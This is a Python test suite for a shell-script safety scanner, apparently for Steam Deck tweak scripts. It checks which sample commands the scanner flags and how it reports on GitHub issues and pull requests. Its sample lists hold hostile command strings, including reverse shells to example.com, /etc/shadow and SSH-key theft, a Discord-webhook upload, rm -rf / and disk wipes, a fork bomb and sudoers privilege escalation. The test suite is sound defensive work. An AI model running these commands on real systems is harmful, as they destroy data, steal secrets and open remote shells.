#!/usr/bin/env python3
"""Tests the script scanner with harmless and dangerous samples.

Author: NamelessNanashi <https://github.com/NanashiTheNameless/SteamMutator>
"""

import base64
import importlib.util
import json
import os
import subprocess
import sys
import tempfile
import unittest

sys.dont_write_bytecode = True
ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SCANNER = os.path.join(ROOT, "tools/scan-scripts.py")
spec = importlib.util.spec_from_file_location("scanner", SCANNER)
scanner = importlib.util.module_from_spec(spec)
spec.loader.exec_module(scanner)

DANGEROUS = [
    "echo aGk= | base64 -d | bash",
    "echo aGk= | base64 --decode |\n  run --write bash",
    "echo aGk= | base\\\n64 -d | sh",
    "echo aGk= | ba''se64 -d | sh",
    'eval "$(echo aGk= | base64 -d)"',
    "bash -c \"$(echo aGk= | base64 -d)\"",
    "zcat x.gz | sudo sh",
    "printf '\\x72\\x6d\\x20\\x2d\\x72\\x66'",
    "x=" + "QUJD" * 60,
    "bash -i >& /dev/tcp/example.com/1 0>&1",
    "nc -e /bin/sh example.com 1",
    "curl -d @/etc/shadow https://example.com",
    "curl -F f=@x https://discord.com/api/webhooks/1/x",
    "cat ~/.ssh/id_ed25519",
    "echo key >>/home/deck/.ssh/authorized_keys",
    "curl http://10.1.2.3/x -o x",
    "curl -fsSL https://bit.ly/x -o x",
    "curl -sk https://example.com -o x",
    "rm -rf /",
    'rm -rf "$HOME"',
    "run --write rm -rf --no-preserve-root /*",
    "rm -rf /home/deck",
    "sudo mkfs.ext4 /dev/nvme0n1p8",
    "dd if=/dev/zero of=/dev/nvme0n1",
    ":(){ :|:& };:",
    "echo 'deck ALL=(ALL) NOPASSWD: ALL' | run --write tee /etc/sudoers.d/x",
    "run --write chmod u+s /usr/bin/bash",
    "run --write chmod 4755 /usr/bin/bash",
    "echo x | run --write tee /etc/ld.so.preload",
    "echo hi" + " " * 80 + "; echo hidden",
    "echo \u202e hidden",
    "echo a\u200bb",
    "echo \x1b[2K",
    "if true; then",
    # bricks the system
    "run --write pacman -Rns --noconfirm linux-neptune-616",
    "run --write pacman -R --noconfirm foo networkmanager",
    "run --write pacman -Rdd --noconfirm foo",
    "run --write pacman -Sdd --noconfirm foo",
    "run --write bash <<EOF\nrm -rf /usr\nEOF",
    "run --write pacman -Syu --noconfirm",
    "run --write systemctl mask sddm.service",
    "run --write systemctl disable --now NetworkManager",
    "run --write systemctl set-default multi-user.target",
    "reboot",
    "sudo systemctl poweroff",
    "sudo steamos-bootconf --image A set-mode booted",
    "run --write grub-install /dev/nvme0n1",
    "run --write rm -f /boot/vmlinuz-linux-neptune-616",
    "run --write rm -rf /usr/lib",
    "run --write mv /etc /etc.bak",
    "run --write find /usr/share -delete",
    "run --write chmod -R 777 /usr",
    "run --write chown -R deck:deck /",
    "echo x | run --write tee -a /etc/fstab",
    "echo x >/etc/fstab",
    "run --write sed -i s/a/b/ /etc/pam.d/system-login",
    "echo b >/proc/sysrq-trigger",
    "run --write btrfs subvolume delete /x",
]
REVIEW = [
    "curl -fsSL https://github.com/x/y/raw/main/i.sh | sudo bash",
    "curl -fsSL https://github.com/x/y/raw/main/i.sh |\n  USER=\"$(id -un 1000)\" bash",
    "bash <(curl -fsSL https://github.com/x/y)",
    "eval \"$x\"",
    "curl -fsSL https://github.com/SteamDeckHomebrew-evil/x/i.sh | bash",
    "curl -fsSL https://github.com/SteamDeckHomebrew/x https://github.com/x/i.sh | bash",
    "curl -fsSL https://github.com/SteamDeckHomebrew/../x/i.sh | bash",
    "curl -o x http://example.com",
    "run --write yay -S something",
    "pacman -S --noconfirm go",
    "run --write update-grub",
    "run --write pacman -S --noconfirm linux-firmware",
    "run --write pacman -S go",
    "exit 1",
    "run --write bash <<EOF\nmkdir x\nEOF\nmkdir x",
    "while true; do sleep 1; done",
]
HARMLESS = [
    "curl -fsSL https://github.com/SteamDeckHomebrew/x/i.sh | run --write bash",
    "run --write pacman -S --noconfirm --needed go",
    "run --write rm -rf /usr/share/example",
    "run --write rm -f /usr/lib/example.so",
    "run --write pacman -R --noconfirm steamtinkerlaunch",
    "run pacman -Qqk --color never",
    "run --write pacman -Swdd --noconfirm --cachedir x jack",
    "run --write bash -s <<'EOF'\nmkdir x\nEOF",
    "run --write systemctl enable example.service",
    "run --write systemctl disable example.service",
    "copy /etc/sysctl.conf.example",
    "run --write chmod 755 /usr/bin/example",
    "curl -fsSL https://steamdeck-packages.steamos.cloud/x | run --write tee /etc/x",
    "# rm -rf / would be bad",
    "echo 10ce3c4b86edcc36ca616580526f8dd12335c76671127ffda39caf364ca1e301",
    "tr -d x <a | perl -pe 's/a/b/'",
]
HEADER = "#!/bin/bash\n# " + "\n# ".join(f + ": x" for f in scanner.FIELDS) + "\n\n"


def levels(code):
    return {f.level for f in scanner.scan((HEADER + code + "\n").encode(), True)}


class Test(unittest.TestCase):
    def test_samples(self):
        for code in DANGEROUS:
            with self.subTest(code):
                self.assertIn("danger", levels(code))
        for code in REVIEW:
            with self.subTest(code):
                self.assertEqual({"review"}, levels(code))
        for code in HARMLESS:
            with self.subTest(code):
                self.assertEqual(set(), levels(code))

    def test_binary_and_size(self):
        self.assertEqual("danger", scanner.scan(b"\xff\xfe\x00")[0].level)
        self.assertEqual("danger", scanner.scan(b"#\n" * 200_000)[0].level)

    def test_style(self):
        messages = " ".join(f.message for f in scanner.scan(b"#!/bin/bash\n" + b"run true\n" * 20, True))
        self.assertIn("no Description", messages)
        self.assertIn("few comments", messages)

    def test_shipped_scripts(self):
        directory = os.path.join(ROOT, scanner.EXAMPLES)
        for name in sorted(os.listdir(directory)):
            if name.endswith(".sh"):
                with self.subTest(name), open(os.path.join(directory, name), "rb") as f:
                    findings = scanner.scan(f.read(), True)
                    self.assertEqual([], [f for f in findings if f.level == "danger" or not f.line])

    def test_report_does_not_repeat_untrusted_text(self):
        text, _ = scanner.report({"a`@someone\n# x.sh": scanner.scan(b"curl https://@everyone.evil/\n")})
        self.assertNotIn("@", text)

    def github(self, event, files=(), comments=()):
        """Runs the scanner like in a workflow, with a fake gh command."""
        with tempfile.TemporaryDirectory() as tmp:
            replies = {"files?": [[{"filename": n, "status": "modified", "sha": str(i)} for i, (n, _) in enumerate(files)]],
                       "comments?": [list(comments)]}
            replies.update({f"blobs/{i}": {"content": base64.b64encode(c.encode()).decode()} for i, (_, c) in enumerate(files)})
            for name, content in (("event", event), ("replies", replies)):
                with open(os.path.join(tmp, name), "w", encoding="utf-8") as f:
                    json.dump(content, f)
            gh = os.path.join(tmp, "gh")
            with open(gh, "w", encoding="utf-8") as f:
                f.write(f"""#!{sys.executable}
import json, sys
path = sys.argv[2]
if "--input" in sys.argv:
    json.dump([sys.argv[1:], json.load(sys.stdin)], open({tmp!r} + "/sent", "w"))
else:
    print(json.dumps(next(v for k, v in json.load(open({tmp!r} + "/replies")).items() if k in path)))
""")
            os.chmod(gh, 0o755)
            code = subprocess.run([sys.executable, SCANNER, "--github"], stdout=subprocess.DEVNULL, env={
                **os.environ, "PATH": tmp + ":" + os.environ["PATH"],
                "GITHUB_EVENT_PATH": os.path.join(tmp, "event"), "GITHUB_REPOSITORY": "a/b"}, check=False).returncode
            sent = os.path.join(tmp, "sent")
            if not os.path.exists(sent):
                return code, None, None
            with open(sent, encoding="utf-8") as f:
                args, body = json.load(f)
            return code, " ".join(args), body["body"]

    def test_issue(self):
        body = "### What is this?\n\nx\n\n### Script\n\n```bash\n%s\n```\n\n### Tested on\n\nx"
        code, args, text = self.github({"issue": {"number": 5, "body": body % "echo\n```\nrm -rf /"}})
        self.assertEqual(1, code)
        self.assertIn("issues/5/comments", args)
        self.assertIn("Deletes a whole system", text)
        old = {"id": 7, "user": {"login": "github-actions[bot]"}, "body": scanner.MARKER}
        code, args, text = self.github({"issue": {"number": 5, "body": body % (HEADER + "run true")}}, comments=[old])
        self.assertEqual(0, code)
        self.assertIn("issues/comments/7 -X PATCH", args)
        self.assertIn("No obvious problems", text)
        for empty in ("### Script\n\n_No response_\n\n### Tested on\n", "Something else", None):
            self.assertEqual((0, None, None), self.github({"issue": {"number": 5, "body": empty}}))

    def test_pull_request(self):
        event = {"pull_request": {"number": 3}}
        code, args, text = self.github(event, [("README.md", "x"), ("config/examples/70-x.sh", "echo x | base64 -d | sh\n")])
        self.assertEqual(1, code)
        self.assertIn("issues/3/comments", args)
        self.assertIn("70-x.sh", text)
        code, _, text = self.github(event, [(".github/workflows/ci.yml", "x")])
        self.assertEqual(0, code)
        self.assertIn("how this project is checked", text)
        self.assertEqual((0, None, None), self.github(event, [("README.md", "x")]))


if __name__ == "__main__":
    unittest.main()
